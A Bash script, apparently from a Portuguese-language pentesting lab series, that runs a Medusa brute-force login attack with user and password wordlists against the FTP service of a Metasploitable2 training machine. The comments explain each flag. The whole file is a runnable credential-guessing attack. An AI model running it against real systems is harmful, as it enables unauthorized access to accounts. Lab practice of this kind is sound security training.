#!/bin/bash
# ==========================================================
# 02_ftp_bruteforce.sh
# Cenário 1: força bruta contra o serviço FTP (vsftpd) do
# Metasploitable2 usando o Medusa.
# ==========================================================

set -e

ALVO="${1:-192.168.56.101}"   # passe o IP como argumento, ex: ./02_ftp_bruteforce.sh 192.168.56.105
USUARIOS="../wordlists/usuarios.txt"
SENHAS="../wordlists/senhas.txt"

echo "[*] Alvo: $ALVO"
echo "[*] Iniciando ataque de força bruta em FTP (porta 21) com Medusa..."
echo ""

medusa -h "$ALVO" \
       -U "$USUARIOS" \
       -P "$SENHAS" \
       -M ftp \
       -t 4 \
       -f \
       -v 6

# Flags:
#  -h   host alvo
#  -U   lista de usuários
#  -P   lista de senhas
#  -M   módulo do serviço (ftp)
#  -t   threads paralelas (4 = moderado, evita sobrecarregar/derrubar o serviço)
#  -f   para assim que encontrar a 1ª combinação válida
#  -v 6 verbosidade máxima (mostra cada tentativa)
